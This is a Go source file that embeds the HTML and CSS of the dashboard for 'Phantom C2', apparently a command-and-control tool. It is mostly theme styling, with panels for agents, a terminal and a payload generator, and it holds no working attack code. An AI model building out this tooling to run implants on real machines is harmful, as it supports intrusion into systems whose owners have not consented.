package webui

const dashboardHTML = `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Phantom C2</title>
<style>
:root, [data-theme="dark"] {
  /* ── Surfaces (deep midnight) ── */
  --bg-primary:    #05070f;
  --bg-secondary:  #090d1a;
  --bg-card:       #0e1424;
  --bg-hover:      #141b30;
  --bg-input:      #0a101f;
  --border:        #1c2440;
  --border-light:  #273154;

  /* ── Text ── */
  --text-primary:   #eef1f8;
  --text-secondary: #8b96b5;
  --text-muted:     #556183;

  /* ── Color 1: Violet (primary) ── */
  --violet:       #8b5cf6;
  --violet-light: #c4b5fd;
  --violet-dim:   rgba(139,92,246,0.14);
  --violet-glow:  rgba(139,92,246,0.30);

  /* ── Color 2: Cyan (data / online / highlights) ── */
  --cyan:         #22d3ee;
  --cyan-light:   #a5f3fc;
  --cyan-dim:     rgba(34,211,238,0.12);
  --cyan-glow:    rgba(34,211,238,0.22);

  /* ── Color 3: Fuchsia (secondary accent) ── */
  --fuchsia:      #e879f9;
  --fuchsia-dim:  rgba(232,121,249,0.12);
  --fuchsia-glow: rgba(232,121,249,0.22);

  /* ── Color 4: Red (destructive only) ── */
  --red:          #f43f5e;
  --red-dim:      rgba(244,63,94,0.14);

  /* ── Aliases for backwards compat ── */
  --accent:       var(--violet);
  --accent-light: var(--violet-light);
  --accent-glow:  var(--violet-dim);
  --green:        var(--cyan);
  --green-dim:    var(--cyan-dim);
  --yellow:       var(--fuchsia);
  --yellow-dim:   var(--fuchsia-dim);
  --blue:         var(--cyan);
  --blue-dim:     var(--cyan-dim);
  --purple:       var(--violet-light);

  --radius:    10px;
  --radius-lg: 16px;
  --shadow:    0 8px 40px rgba(0,0,0,0.55);
  --glass:     rgba(255,255,255,0.03);
  --glow-purple: 0 0 28px rgba(139,92,246,0.25);
  --glow-green:  0 0 28px rgba(34,211,238,0.18);
  --glow-blue:   0 0 28px rgba(34,211,238,0.18);
  --grad-accent: linear-gradient(135deg, var(--violet) 0%, var(--fuchsia) 55%, var(--cyan) 100%);
}
[data-theme="light"] {
  --bg-primary:    #f5f6fb;
  --bg-secondary:  #ffffff;
  --bg-card:       #ffffff;
  --bg-hover:      #eef0f8;
  --bg-input:      #f8f9fc;
  --border:        #dfe3f0;
  --border-light:  #eaeef7;
  --text-primary:  #111827;
  --text-secondary:#4b5563;
  --text-muted:    #9ca3af;

  --violet:        #7c3aed;
  --violet-light:  #6d28d9;
  --violet-dim:    rgba(124,58,237,0.08);
  --violet-glow:   rgba(124,58,237,0.15);

  --cyan:          #0891b2;
  --cyan-light:    #0e7490;
  --cyan-dim:      rgba(8,145,178,0.08);
  --cyan-glow:     rgba(8,145,178,0.12);

  --fuchsia:       #c026d3;
  --fuchsia-dim:   rgba(192,38,211,0.08);
  --fuchsia-glow:  rgba(192,38,211,0.12);

  --red:           #dc2626;
  --red-dim:       rgba(220,38,38,0.08);

  --accent:        var(--violet);
  --accent-light:  var(--violet-light);
  --accent-glow:   var(--violet-dim);
  --green:         var(--cyan);
  --green-dim:     var(--cyan-dim);
  --yellow:        var(--fuchsia);
  --yellow-dim:    var(--fuchsia-dim);
  --blue:          var(--cyan);
  --blue-dim:      var(--cyan-dim);
  --purple:        var(--violet-light);

  --shadow: 0 4px 24px rgba(0,0,0,0.08);
  --grad-accent: linear-gradient(135deg, var(--violet) 0%, var(--fuchsia) 55%, var(--cyan) 100%);
}

* { margin:0; padding:0; box-sizing:border-box; }
body {
  background:
    radial-gradient(1200px 600px at 85% -10%, rgba(139,92,246,0.14), transparent 60%),
    radial-gradient(900px 500px at -10% 20%, rgba(34,211,238,0.10), transparent 55%),
    radial-gradient(800px 500px at 50% 110%, rgba(232,121,249,0.10), transparent 55%),
    var(--bg-primary);
  color: var(--text-primary); font-family: 'Inter', 'Segoe UI', system-ui, -apple-system, sans-serif; font-size: 13px; line-height: 1.5;
}
::-webkit-scrollbar { width: 6px; }
::-webkit-scrollbar-track { background: var(--bg-primary); }
::-webkit-scrollbar-thumb { background: var(--border); border-radius: 3px; }

/* ══════ TOPBAR ══════ */
.topbar {
  background: linear-gradient(135deg, var(--bg-secondary) 0%, rgba(139,92,246,0.10) 45%, rgba(34,211,238,0.05) 100%);
  border-bottom: 1px solid var(--border);
  padding: 0 20px;
  height: 52px;
  width: 100%;
  min-height: 52px;
  max-height: 52px;
  display: flex;
  align-items: center;
  justify-content: space-between;
  flex-wrap: nowrap;
  flex-shrink: 0;
  position: fixed; top: 0; left: 0; right: 0; z-index: 200;
  overflow: hidden;
  backdrop-filter: blur(10px);
  box-shadow: 0 1px 20px rgba(0,0,0,0.3);
}
.topbar-left { display: flex; align-items: center; gap: 14px; flex-shrink: 0; }
.brand {
  display: flex; align-items: center; gap: 10px;
  font-size: 17px; font-weight: 800; letter-spacing: -0.3px;
  background: var(--grad-accent);
  -webkit-background-clip: text; background-clip: text;
  -webkit-text-fill-color: transparent; color: transparent;
}
.brand-icon {
  width: 36px; height: 36px; display: flex; align-items: center; justify-content: center;
}
.brand-icon svg { width: 36px; height: 36px; filter: drop-shadow(0 0 6px rgba(124,58,237,0.5)); }
.brand small { font-size: 10px; color: var(--text-muted); font-weight: 400; margin-left: 4px; }
.topbar-center { display: flex; flex: 1; }
.topbar-right { display: flex; align-items: center; gap: 10px; flex-shrink: 0; white-space: nowrap; }
.pulse { width: 8px; height: 8px; background: var(--green); border-radius: 50%; box-shadow: 0 0 8px var(--green); animation: pulse 2s infinite; }
@keyframes pulse { 0%,100%{opacity:1} 50%{opacity:0.4} }
.top-label { font-size: 11px; color: var(--text-muted); }

/* ══════ LAYOUT ══════ */
.app { display: flex; height: calc(100vh - 52px); margin-top: 52px; }
.sidebar {
  width: 96px; background: linear-gradient(180deg, var(--bg-secondary) 0%, rgba(10,14,26,0.95) 100%);
  border-right: 1px solid var(--border);
  display: flex; flex-direction: column; align-items: center; padding: 14px 0; gap: 2px;
  overflow-y: auto;
}
.sidebar-btn {
  width: 80px; padding: 9px 4px 7px; border-radius: 10px; border: none; cursor: pointer;
  background: transparent; color: var(--text-muted); font-size: 24px;
  display: flex; flex-direction: column; align-items: center; justify-content: center;
  gap: 3px; transition: all 0.2s; position: relative;
}
.sidebar-btn .sb-label {
  font-size: 10px; font-weight: 600; letter-spacing: 0.4px; text-transform: uppercase;
}
.sidebar-btn:hover { background: var(--bg-hover); color: var(--text-primary); transform: scale(1.05); }
.sidebar-btn.active {
  background: linear-gradient(90deg, var(--violet-dim), var(--fuchsia-dim));
  color: var(--accent-light);
  box-shadow: inset 3px 0 0 var(--violet), var(--glow-purple);
  border-radius: 0 10px 10px 0;
}
.sidebar-btn .badge-count {
  position: absolute; top: 2px; right: 6px; width: 18px; height: 18px;
  background: var(--red); color: white; border-radius: 50%; font-size: 9px;
  display: flex; align-items: center; justify-content: center; font-weight: 700;
}
.sidebar-divider { width: 48px; height: 1px; background: var(--border); margin: 6px 0; }
.content { flex: 1; overflow-y: auto; padding: 20px; }
.page { display: none; opacity: 0; } .page.active { display: block; animation: fadeIn 0.3s ease forwards; }
@keyframes fadeIn { from { opacity: 0; transform: translateY(8px); } to { opacity: 1; transform: translateY(0); } }

/* ══════ STATS ══════ */
.stats-grid { display: grid; grid-template-columns: repeat(4,1fr); gap: 14px; margin-bottom: 20px; }
.stat-card {
  background: var(--bg-card);
  border: 1px solid var(--border);
  border-radius: var(--radius-lg);
  padding: 20px 18px; position: relative; overflow: hidden;
  transition: all 0.25s ease; cursor: default;
}
.stat-card:hover { transform: translateY(-2px); }
.stat-card::before {
  content: ''; position: absolute; top: 0; left: 0; right: 0; height: 2px;
}
.stat-card::after {
  content: ''; position: absolute; bottom: -30px; right: -20px; width: 100px; height: 100px;
  border-radius: 50%; filter: blur(50px); opacity: 0.07;
}
.stat-card.purple::before { background: linear-gradient(90deg, var(--violet), var(--violet-light)); }
.stat-card.purple::after  { background: var(--violet); }
.stat-card.purple:hover   { border-color: var(--violet); box-shadow: 0 0 28px var(--violet-glow); }
.stat-card.green::before  { background: linear-gradient(90deg, var(--cyan), var(--cyan-light)); }
.stat-card.green::after   { background: var(--cyan); }
.stat-card.green:hover    { border-color: var(--cyan); box-shadow: 0 0 28px var(--cyan-glow); }
.stat-card.blue::before   { background: linear-gradient(90deg, var(--cyan), var(--violet-light)); }
.stat-card.blue::after    { background: var(--cyan); }
.stat-card.blue:hover     { border-color: var(--cyan); box-shadow: 0 0 28px var(--cyan-glow); }
.stat-card.yellow::before { background: linear-gradient(90deg, var(--violet-light), var(--cyan)); }
.stat-card.yellow::after  { background: var(--violet); }
.stat-card.yellow:hover   { border-color: var(--violet-light); box-shadow: 0 0 28px var(--violet-glow); }
.stat-label  { font-size: 10px; color: var(--text-muted); text-transform: uppercase; letter-spacing: 1.4px; font-weight: 600; }
.stat-value  { font-size: 34px; font-weight: 800; margin-top: 8px; letter-spacing: -1.5px; line-height: 1; }
.stat-value.purple { color: var(--violet-light); }
.stat-value.green  { color: var(--cyan); }
.stat-value.blue   { color: var(--cyan-light); }
.stat-value.yellow { color: var(--violet-light); }
.stat-sub    { font-size: 11px; color: var(--text-muted); margin-top: 6px; }

/* ══════ CARDS / PANELS ══════ */
.card {
  background: var(--bg-card);
  border: 1px solid var(--border);
  border-radius: var(--radius-lg); margin-bottom: 16px; overflow: hidden;
  transition: border-color 0.2s, box-shadow 0.2s;
}
.card:hover { border-color: var(--border-light); box-shadow: 0 8px 40px rgba(0,0,0,0.35); }
.card-header {
  padding: 13px 18px; border-bottom: 1px solid var(--border);
  display: flex; justify-content: space-between; align-items: center;
  background: rgba(0,0,0,0.15);
}
.card-header h3 { font-size: 13px; font-weight: 600; color: var(--text-primary); display: flex; align-items: center; gap: 8px; }
.card-header h3 span { font-size: 15px; }
.card-body { padding: 0; }
.card-body.padded { padding: 18px; }

/* ══════ TABLE ══════ */
table { width: 100%; border-collapse: collapse; table-layout: fixed; }
th {
  padding: 10px 16px; text-align: left; font-size: 10px; text-transform: uppercase;
  letter-spacing: 1.2px; color: var(--text-muted); font-weight: 600;
  background: rgba(0,0,0,0.25); border-bottom: 1px solid var(--border);
  overflow: hidden; text-overflow: ellipsis; white-space: nowrap;
}
td { padding: 11px 16px; border-bottom: 1px solid rgba(42,48,80,0.3); font-size: 13px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }
tr { transition: all 0.2s ease; }
tr:nth-child(even) td { background: rgba(0,0,0,0.08); }
tr:hover td { background: var(--accent-glow); border-color: rgba(124,58,237,0.1); }
tr.clickable { cursor: pointer; }

/* ══════ BADGES ══════ */
.badge {
  display: inline-flex; align-items: center; gap: 5px;
  padding: 3px 10px; border-radius: 20px; font-size: 11px; font-weight: 600;
}
.b-active   { background: var(--cyan-dim);   color: var(--cyan); }
.b-running  { background: var(--cyan-dim);   color: var(--cyan); }
.b-complete { background: var(--cyan-dim);   color: var(--cyan-light); }
.b-dormant  { background: var(--violet-dim); color: var(--violet-light); }
.b-pending  { background: var(--violet-dim); color: var(--violet-light); }
.b-sent     { background: var(--violet-dim); color: var(--violet-light); }
.b-dead     { background: var(--red-dim);    color: var(--red); }
.b-stopped  { background: var(--red-dim);    color: var(--red); }
.b-error    { background: var(--red-dim);    color: var(--red); }
.b-idle     { background: var(--violet-dim); color: var(--violet-light); }
.badge-dot { width: 6px; height: 6px; border-radius: 50%; }
.b-active .badge-dot  { background: var(--cyan);   box-shadow: 0 0 6px var(--cyan);   animation: dotPulse 2s infinite; }
.b-dormant .badge-dot { background: var(--violet-light); animation: dotPulse 3s infinite; }
.b-dead .badge-dot    { background: var(--red); }
@keyframes dotPulse { 0%,100%{box-shadow: 0 0 4px currentColor} 50%{box-shadow: 0 0 14px currentColor} }

/* ══════ AGENT CARDS ══════ */
.agent-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(320px, 1fr)); gap: 14px; padding: 18px; }
.agent-card {
  display: flex; align-items: center; gap: 12px;
  background: var(--bg-secondary);
  border: 1px solid var(--border); border-radius: var(--radius);
  padding: 8px 12px; cursor: pointer; transition: border-color .2s, background .2s;
  position: relative; overflow: hidden;
}
.agent-card::before {
  content: ''; position: absolute; left: 0; top: 0; bottom: 0; width: 3px;
  background: var(--accent); opacity: 0; transition: opacity 0.2s;
}
.agent-card:hover { border-color: var(--accent); background: rgba(124,58,237,0.06); }
.agent-card:hover::before { opacity: 1; }
.agent-top { display: flex; justify-content: space-between; align-items: start; margin-bottom: 12px; }
.agent-name { font-size: 15px; font-weight: 700; color: var(--accent-light); }
.agent-os { display: flex; align-items: center; gap: 5px; font-size: 12px; color: var(--text-secondary); margin-top: 3px; }
.agent-details { display: grid; grid-template-columns: 1fr 1fr; gap: 8px; }
.agent-detail { }
.agent-detail-label { font-size: 10px; color: var(--text-muted); text-transform: uppercase; letter-spacing: 0.8px; }
.agent-detail-value { font-size: 13px; color: var(--text-primary); margin-top: 1px; }

/* ══════ TERMINAL ══════ */
.terminal {
  background: #060912;
  border: 1px solid #1a1f38;
  border-radius: var(--radius-lg);
  overflow: hidden;
  box-shadow: 0 20px 60px rgba(0,0,0,0.7), 0 0 0 1px rgba(124,58,237,0.08);
}
.term-bar {
  background: linear-gradient(90deg, #0d1020 0%, #111525 100%);
  padding: 10px 16px; display: flex; align-items: center;
  gap: 8px; border-bottom: 1px solid #1a1f38;
}
.term-dot { width: 12px; height: 12px; border-radius: 50%; cursor: default; }
.term-dot.r { background: #ff5f57; box-shadow: 0 0 6px rgba(255,95,87,0.5); }
.term-dot.y { background: #febc2e; box-shadow: 0 0 6px rgba(254,188,46,0.5); }
.term-dot.g { background: #28c840; box-shadow: 0 0 6px rgba(40,200,64,0.5); }
.term-title {
  color: #3a4060; font-size: 12px; margin-left: 10px; font-weight: 500;
  letter-spacing: 0.5px; font-family: monospace;
}
.term-body {
  padding: 18px 20px; min-height: 300px; max-height: 480px; overflow-y: auto;
  font-family: 'JetBrains Mono', 'Fira Code', 'Cascadia Code', 'Consolas', monospace;
  font-size: 13px; line-height: 1.85; letter-spacing: 0.02em;
  background: #060912;
}
.term-body::-webkit-scrollbar { width: 4px; }
.term-body::-webkit-scrollbar-track { background: transparent; }
.term-body::-webkit-scrollbar-thumb { background: #1e2440; border-radius: 2px; }

/* Output line types */
.term-cmd  { color: var(--violet-light); font-weight: 700; }
.term-line { color: #e2e8f0; }
.term-error { color: #ff6b6b; text-shadow: 0 0 8px rgba(255,107,107,0.3); }
.term-info  { color: var(--cyan); }
.term-success { color: #4ade80; text-shadow: 0 0 8px rgba(74,222,128,0.2); }
.term-output { color: #c8d0e8; white-space: pre-wrap; word-break: break-all; }
.term-dim { color: #3a4060; }

/* Fancy terminal hero banner */
.term-hero { text-align: center; padding: 6px 0 10px; }
.term-hero-title {
  font-family: 'JetBrains Mono', 'Fira Code', 'Consolas', monospace;
  font-size: 22px; font-weight: 800; letter-spacing: 3px;
  background: linear-gradient(120deg, var(--violet-light), var(--cyan) 55%, var(--fuchsia));
  -webkit-background-clip: text; background-clip: text;
  -webkit-text-fill-color: transparent;
  filter: drop-shadow(0 0 16px rgba(139,92,246,0.35));
}
.term-hero-sub {
  font-size: 11px; letter-spacing: 4px; text-transform: uppercase;
  color: var(--cyan); opacity: 0.7; margin-top: 3px;
}
.term-hero-rule {
  height: 1px; margin: 12px 4px 0;
  background: linear-gradient(90deg, transparent, var(--accent), transparent);
  opacity: 0.45;
}

/* Highlight patterns in output */
.term-ip    { color: var(--cyan-bright); font-weight: 600; }
.term-flag  { color: #ffd700; font-weight: 700; text-shadow: 0 0 10px rgba(255,215,0,0.4); }
.term-path  { color: #a78bfa; }

.term-input-row {
  display: flex; align-items: center; padding: 10px 20px;
  background: #080b16;
  border-top: 1px solid #1a1f38;
  transition: border-color 0.2s;
}
.term-input-row:focus-within {
  border-top-color: rgba(124,58,237,0.4);
  background: #090c18;
}
.term-prompt {
  font-family: 'JetBrains Mono', 'Fira Code', 'Consolas', monospace;
  font-size: 13px; margin-right: 10px; white-space: nowrap; font-weight: 700;
  color: var(--violet-light);
  text-shadow: 0 0 12px rgba(167,139,250,0.4);
  letter-spacing: 0.02em;
}
.term-input {
  flex: 1; background: none; border: none;
  color: #e2e8f0;
  font-family: 'JetBrains Mono', 'Fira Code', 'Consolas', monospace;
  font-size: 13px; outline: none;
  caret-color: var(--violet-light);
  letter-spacing: 0.02em;
}
.term-input::placeholder { color: #2a3050; }

/* ══════ QUICK ACTIONS ══════ */
.quick-actions { display: flex; gap: 6px; flex-wrap: wrap; margin-bottom: 14px; }
.qbtn {
  padding: 6px 12px; border-radius: 6px; border: 1px solid var(--border);
  background: var(--bg-card); color: var(--text-secondary); cursor: pointer;
  font-size: 11px; font-weight: 500; transition: all 0.2s ease;
  font-family: monospace;
}
.qbtn:hover { border-color: var(--accent); color: var(--accent-light); background: var(--accent-glow); transform: translateY(-1px); box-shadow: 0 2px 8px rgba(124,58,237,0.2); }
.qbtn:active { transform: translateY(0); }
.qbtn.danger { border-color: rgba(239,68,68,0.3); }
.qbtn.danger:hover { border-color: var(--red); color: var(--red); background: var(--red-dim); }

/* ══════ COPY TOAST ══════ */
.copy-toast {
  position: fixed; bottom: 28px; left: 50%; transform: translateX(-50%) translateY(20px);
  background: var(--violet); color: #fff; padding: 8px 20px; border-radius: 20px;
  font-size: 12px; font-weight: 600; letter-spacing: 0.3px;
  opacity: 0; pointer-events: none; z-index: 9999;
  transition: opacity 0.2s, transform 0.2s;
  box-shadow: 0 4px 20px rgba(124,58,237,0.4);
}
.copy-toast.show { opacity: 1; transform: translateX(-50%) translateY(0); }

.copyable { cursor: pointer; position: relative; transition: color 0.15s; }
.copyable:hover { color: var(--violet-light) !important; }
.copyable:hover::after {
  content: '⎘'; font-size: 10px; margin-left: 4px; opacity: 0.6;
  vertical-align: middle;
}

/* ══════ GEO FLAG ══════ */
.geo-flag { font-size: 14px; margin-right: 4px; vertical-align: middle; }
.geo-country { font-size: 10px; color: var(--text-muted); margin-left: 4px; vertical-align: middle; }

/* ══════ COMMAND PALETTE ══════ */
#cmd-palette-overlay {
  display: none; position: fixed; inset: 0; z-index: 10000;
  background: rgba(0,0,0,0.7); backdrop-filter: blur(4px);
  align-items: flex-start; justify-content: center; padding-top: 120px;
}
#cmd-palette-overlay.open { display: flex; }
#cmd-palette {
  width: 580px; max-height: 480px;
  background: #0d1020; border: 1px solid var(--violet);
  border-radius: 12px; overflow: hidden;
  box-shadow: 0 30px 80px rgba(0,0,0,0.8), 0 0 0 1px rgba(124,58,237,0.2);
  display: flex; flex-direction: column;
}
#cmd-palette-input {
  width: 100%; padding: 16px 20px; background: transparent; border: none;
  border-bottom: 1px solid #1e2440; color: var(--text-primary);
  font-size: 15px; font-family: 'JetBrains Mono', monospace; outline: none;
  caret-color: var(--violet-light);
}
#cmd-palette-input::placeholder { color: #2a3050; }
#cmd-palette-results { overflow-y: auto; max-height: 380px; padding: 6px 0; }
#cmd-palette-results::-webkit-scrollbar { width: 3px; }
#cmd-palette-results::-webkit-scrollbar-thumb { background: #1e2440; }
.palette-item {
  display: flex; align-items: center; gap: 12px;
  padding: 10px 20px; cursor: pointer; transition: background 0.1s;
}
.palette-item:hover, .palette-item.active { background: var(--violet-dim); }
.palette-item .pi-icon { font-size: 16px; width: 24px; text-align: center; flex-shrink: 0; }
.palette-item .pi-cmd { font-family: monospace; font-size: 13px; font-weight: 700; color: var(--violet-light); min-width: 160px; }
.palette-item .pi-desc { font-size: 12px; color: var(--text-muted); flex: 1; }
.palette-item .pi-cat { font-size: 10px; font-weight: 700; padding: 2px 7px; border-radius: 8px; background: rgba(124,58,237,0.1); color: #6060a0; }
.palette-sep { padding: 6px 20px 2px; font-size: 10px; font-weight: 700; color: #2a3050; text-transform: uppercase; letter-spacing: 1.5px; }

/* ══════ PAYLOAD GENERATOR ══════ */
.pl-cat-btn {
  padding: 7px 14px; border-radius: 6px; border: 1px solid var(--border);
  background: var(--bg-input); color: var(--text-muted); cursor: pointer;
  font-size: 12px; font-weight: 500; transition: all 0.15s; white-space: nowrap;
}
.pl-cat-btn:hover { border-color: var(--violet); color: var(--violet-light); background: var(--violet-dim); }
.pl-cat-active { border-color: var(--violet) !important; color: var(--violet-light) !important; background: var(--violet-dim) !important; font-weight: 700 !important; }
.pl-type-card {
  display: flex; flex-direction: column; gap: 5px; padding: 12px 10px;
  border: 1px solid var(--border); border-radius: 8px; cursor: pointer;
  background: var(--bg-secondary); transition: all 0.15s; text-align: center;
}
.pl-type-card:hover { border-color: var(--violet); background: var(--violet-dim); transform: translateY(-1px); box-shadow: 0 4px 16px rgba(124,58,237,0.15); }
.pl-type-card.selected { border-color: var(--violet) !important; border-width: 2px; background: var(--violet-dim) !important; box-shadow: 0 0 0 3px rgba(124,58,237,0.1); }
.pl-type-card .pt-icon { font-size: 22px; }
.pl-type-card .pt-name { font-size: 11px; font-weight: 700; color: var(--text-primary); }
.pl-type-card .pt-desc { font-size: 9px; color: var(--text-muted); line-height: 1.3; }
.pl-type-card .pt-badge { font-size: 9px; font-weight: 700; padding: 1px 6px; border-radius: 8px; display: inline-block; margin-top: 2px; }

/* ══════ SELECT ══════ */
.select-wrap { position: relative; }
.select-wrap select {
  appearance: none; background: var(--bg-input); border: 1px solid var(--border);
  color: var(--text-primary); padding: 8px 32px 8px 12px; border-radius: var(--radius);
  font-size: 12px; cursor: pointer; outline: none; min-width: 200px;
}
.select-wrap::after {
  content: '▾'; position: absolute; right: 10px; top: 50%; transform: translateY(-50%);
  color: var(--text-muted); pointer-events: none; font-size: 12px;
}

/* ══════ EVENT LOG ══════ */
.event-log {
  font-family: monospace; font-size: 12px; padding: 16px; max-height: 500px;
  overflow-y: auto; line-height: 1.8;
}
.event-item { color: var(--text-muted); padding: 2px 0; }
.event-item:hover { color: var(--text-secondary); }

/* ══════ EMPTY STATE ══════ */
.empty { text-align: center; padding: 48px 20px; color: var(--text-muted); }
.empty-icon { font-size: 40px; margin-bottom: 12px; opacity: 0.5; }
.empty-text { font-size: 14px; }
.empty-sub { font-size: 12px; margin-top: 6px; }

/* ══════ RESPONSIVE ══════ */
@media (max-width: 900px) {
  .stats-grid { grid-template-columns: repeat(2,1fr); }
  .agent-grid { grid-template-columns: 1fr; }
  .sidebar { display: none; }
}

/* ══════ PHANTOM MATRIX FX OVERHAUL ══════ */
:root {
  --matrix-color: #00ff88;
  --matrix-dim: rgba(0,255,136,0.55);
  --matrix-fade: rgba(2,8,5,0.14);
  --fx-grid-line: rgba(0,255,136,0.05);
  --fx-aurora-1: rgba(0,255,136,0.10);
  --fx-aurora-2: rgba(34,211,238,0.08);
  --fx-aurora-3: rgba(57,255,20,0.06);
}
#fx-matrix, #fx-grid, #fx-scan, #fx-vignette {
  position: fixed; inset: 0; width: 100%; height: 100%;
  z-index: -1; pointer-events: none;
}
#fx-matrix { display: block; }
#fx-grid {
  inset: -2px;
  background-image:
    linear-gradient(var(--fx-grid-line) 1px, transparent 1px),
    linear-gradient(90deg, var(--fx-grid-line) 1px, transparent 1px);
  background-size: 44px 44px;
  -webkit-mask-image: radial-gradient(ellipse at 50% 45%, rgba(0,0,0,0.9), transparent 78%);
  mask-image: radial-gradient(ellipse at 50% 45%, rgba(0,0,0,0.9), transparent 78%);
  animation: fxGridPan 28s linear infinite;
}
@keyframes fxGridPan { from { background-position: 0 0, 0 0; } to { background-position: 0 44px, 44px 0; } }
#fx-scan {
  background: repeating-linear-gradient(0deg, rgba(255,255,255,0.022) 0 1px, transparent 1px 3px);
  mix-blend-mode: overlay;
  opacity: 0.55;
  overflow: hidden;
}
#fx-scan::after {
  content: ''; position: absolute; left: 0; right: 0; top: -160px; height: 140px;
  background: linear-gradient(180deg, transparent, var(--fx-aurora-1), transparent);
  animation: fxScanBar 9s linear infinite;
}
@keyframes fxScanBar { 0% { top: -160px; } 100% { top: 110%; } }
#fx-vignette {
  background:
    radial-gradient(ellipse at 50% 0%, var(--fx-aurora-1), transparent 55%),
    radial-gradient(ellipse at 0% 100%, var(--fx-aurora-2), transparent 55%),
    radial-gradient(ellipse at 100% 100%, var(--fx-aurora-3), transparent 52%),
    radial-gradient(ellipse at 50% 50%, transparent 52%, rgba(0,0,0,0.55) 100%);
}
[data-theme="light"] #fx-matrix, [data-theme="light"] #fx-grid,
[data-theme="light"] #fx-scan, [data-theme="light"] #fx-vignette { display: none; }
::selection { background: var(--violet); color: #020805; }

/* Terminal-flavoured chrome */
.brand, .topbar, .sidebar-btn, .stat-value, .stat-label, .card-header h3,
.page-title, h1, h2, h3, .mono, code, pre {
  font-family: 'JetBrains Mono', 'Cascadia Code', Consolas, ui-monospace, monospace;
}
.topbar {
  background: linear-gradient(90deg, var(--bg-secondary) 0%, rgba(10,20,15,0.82) 50%, var(--bg-secondary) 100%) !important;
  backdrop-filter: blur(14px);
  -webkit-backdrop-filter: blur(14px);
  box-shadow: 0 1px 0 var(--border), 0 10px 34px rgba(0,0,0,0.45), 0 0 26px var(--violet-dim);
}
.topbar .brand { letter-spacing: 0.6px; text-shadow: 0 0 20px var(--violet-glow); }
.sidebar {
  background: linear-gradient(180deg, var(--bg-secondary) 0%, rgba(6,12,10,0.92) 100%) !important;
  backdrop-filter: blur(12px);
  -webkit-backdrop-filter: blur(12px);
  border-right: 1px solid var(--border);
  box-shadow: 4px 0 30px rgba(0,0,0,0.35);
}
.sidebar-btn { transition: background 0.2s, transform 0.15s, box-shadow 0.2s; }
.sidebar-btn:hover { text-shadow: 0 0 12px var(--violet-glow); }
.sidebar-btn.active { animation: fxGlowPulse 2.8s ease-in-out infinite; }
@keyframes fxGlowPulse {
  0%, 100% { box-shadow: inset 3px 0 0 var(--violet), 0 0 14px var(--violet-dim); }
  50% { box-shadow: inset 3px 0 0 var(--violet-light), 0 0 26px var(--violet-glow); }
}
.pulse { position: relative; }
.pulse::after {
  content: ''; position: absolute; inset: -4px; border-radius: 50%;
  border: 1px solid var(--green); animation: fxRing 2s ease-out infinite;
}
@keyframes fxRing { 0% { transform: scale(0.6); opacity: 0.9; } 100% { transform: scale(1.9); opacity: 0; } }

/* Cards: HUD corner brackets + neon hover */
.card { position: relative; }
.card::before {
  content: ''; position: absolute; top: -1px; left: -1px; width: 14px; height: 14px;
  border-top: 2px solid var(--violet); border-left: 2px solid var(--violet);
  border-top-left-radius: var(--radius); opacity: 0.55; pointer-events: none;
}
.card::after {
  content: ''; position: absolute; bottom: -1px; right: -1px; width: 14px; height: 14px;
  border-bottom: 2px solid var(--cyan); border-right: 2px solid var(--cyan);
  border-bottom-right-radius: var(--radius); opacity: 0.55; pointer-events: none;
}
.card-header { border-bottom: 1px solid var(--border); }
.card-header h3 { letter-spacing: 0.6px; text-transform: uppercase; font-size: 12px; }
.stat-card { backdrop-filter: blur(8px); -webkit-backdrop-filter: blur(8px); }
.stat-value { text-shadow: 0 0 18px currentColor; letter-spacing: 0.5px; }
.stat-label { letter-spacing: 1.2px; }
::-webkit-scrollbar-thumb { background: var(--border-light); }
::-webkit-scrollbar-thumb:hover { background: var(--violet); box-shadow: 0 0 8px var(--violet-glow); }
[data-theme="light"] .topbar,
[data-theme="light"] .sidebar { background: linear-gradient(135deg, #fff, #f5f3ff 55%, #ecfeff) !important; }
[data-theme="light"] .stat-value { text-shadow: none; }
[data-theme="light"] .card::before, [data-theme="light"] .card::after { opacity: 0.35; }

/* FX mode buttons */
.fx-mode-btn { padding: 8px 12px; border-radius: 8px; border: 1px solid var(--border); background: var(--bg-input); color: var(--text-secondary); font-size: 12px; cursor: pointer; font-family: 'JetBrains Mono', Consolas, monospace; transition: all .18s; }
.fx-mode-btn:hover { border-color: var(--violet); color: var(--text-primary); }
.fx-mode-btn.active { border-color: var(--violet); color: var(--violet-light); box-shadow: 0 0 14px var(--violet-dim); background: var(--violet-dim); }

@media (prefers-reduced-motion: reduce) {
  #fx-matrix { display: none !important; }
  #fx-scan::after, #fx-grid, .sidebar-btn.active, .pulse::after { animation: none !important; }
}
</style>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&family=JetBrains+Mono:wght@400;500;600&display=swap" rel="stylesheet">
</head>
<body>

<!-- Background FX layers -->
<canvas id="fx-matrix" aria-hidden="true"></canvas>
<div id="fx-grid" aria-hidden="true"></div>
<div id="fx-art" aria-hidden="true"><!--FX_ART--></div>
<div id="fx-scan" aria-hidden="true"></div>
<div id="fx-vignette" aria-hidden="true"></div>

<!-- TOPBAR -->
<div class="topbar">
  <div class="topbar-left">
    <div class="brand">
      <div class="brand-icon"><svg viewBox="0 0 100 50" xmlns="http://www.w3.org/2000/svg">
        <defs><linearGradient id="b2grad" x1="0%" y1="0%" x2="100%" y2="100%"><stop offset="0%" style="stop-color:#a78bfa"/><stop offset="100%" style="stop-color:#6d28d9"/></linearGradient></defs>
        <!-- B-2 Spirit Stealth Bomber silhouette -->
        <path d="M50 8 L15 30 L2 28 L8 32 L15 35 L28 38 L42 42 L50 44 L58 42 L72 38 L85 35 L92 32 L98 28 L85 30 Z" fill="url(#b2grad)" stroke="none"/>
        <path d="M50 12 L35 28 L50 36 L65 28 Z" fill="rgba(10,14,26,0.4)" stroke="none"/>
        <circle cx="50" cy="26" r="2" fill="#a78bfa" opacity="0.8"/>
      </svg></div>
      Phantom <small>C2</small>
    </div>
  </div>
  <div class="topbar-center"></div>
  <div class="topbar-right">
    <button onclick="openPalette()" title="Command Palette (Ctrl+K)" style="background:rgba(124,58,237,0.1);border:1px solid rgba(124,58,237,0.3);border-radius:6px;cursor:pointer;font-size:11px;color:var(--violet-light);padding:4px 10px;font-weight:600;letter-spacing:0.3px">⌘ Ctrl+K</button>
